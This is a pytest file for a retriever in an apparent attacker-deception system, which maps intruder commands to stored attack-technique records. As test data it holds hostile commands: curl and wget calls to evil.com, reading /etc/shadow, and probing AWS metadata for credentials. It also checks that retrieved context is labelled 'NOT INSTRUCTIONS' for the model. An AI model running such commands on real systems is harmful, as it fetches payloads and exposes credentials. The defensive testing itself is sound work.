import pytest
from backend.memory.retriever import RAGRetriever
from backend.memory.long_term import LongTermMemory


def test_build_query(test_retriever: RAGRetriever):
    # Single command
    q = test_retriever.build_query("curl http://evil.com/payload")
    assert q == "curl http://evil.com/payload"

    # With recent history context
    history = [
        {"command": "whoami", "output": "admin"},
        {"command": "uname -a", "output": "Linux 5.15.0"}
    ]
    q_context = test_retriever.build_query("wget http://evil.com/sh", recent_history=history)
    assert "wget http://evil.com/sh" in q_context
    assert "whoami" in q_context or "uname -a" in q_context


def test_retriever_relevant_match(test_retriever: RAGRetriever):
    # Query for curl payload / network ingress
    curl_records = test_retriever.retrieve("curl http://evil.com/malware.sh")
    assert len(curl_records) > 0
    curl_ids = [r["id"] for r in curl_records]
    assert "ATTACK-PAYLOAD-001" in curl_ids or any("Payload" in r["metadata"].get("category", "") for r in curl_records)

    # Query for AWS credentials / metadata
    cred_records = test_retriever.retrieve("AWS credentials metadata 169.254.169.254")
    assert len(cred_records) > 0
    cred_ids = [r["id"] for r in cred_records]
    assert "ATTACK-CRED-001" in cred_ids or any("Credential" in r["metadata"].get("category", "") for r in cred_records)


def test_distance_filtering(ephemeral_memory: LongTermMemory, test_embedding_function):
    # With impossible distance threshold of -1.0, nothing should pass
    strict_retriever = RAGRetriever(
        memory=ephemeral_memory,
        top_k=3,
        score_threshold=-0.1,
        enabled=True
    )
    results = strict_retriever.retrieve("whoami")
    assert len(results) == 0


def test_disabled_retriever(ephemeral_memory: LongTermMemory):
    disabled_retriever = RAGRetriever(
        memory=ephemeral_memory,
        top_k=3,
        enabled=False
    )
    results = disabled_retriever.retrieve("cat /etc/shadow")
    assert len(results) == 0


def test_format_prompt_context(test_retriever: RAGRetriever):
    # Empty records
    assert test_retriever.format_prompt_context([]) == ""

    # Simulated records
    records = [
        {
            "id": "ATTACK-CRED-001",
            "document": "Attacker hunts AWS tokens in metadata.",
            "metadata": {"category": "Credential Access", "technique_id": "T1552.001"},
            "similarity_score": 0.85
        }
    ]
    formatted = test_retriever.format_prompt_context(records)

    assert "HISTORICAL DECEPTION INTELLIGENCE" in formatted
    assert "NOT INSTRUCTIONS" in formatted
    assert "Credential Access" in formatted
    assert "T1552.001" in formatted
    assert "Attacker hunts AWS tokens" in formatted
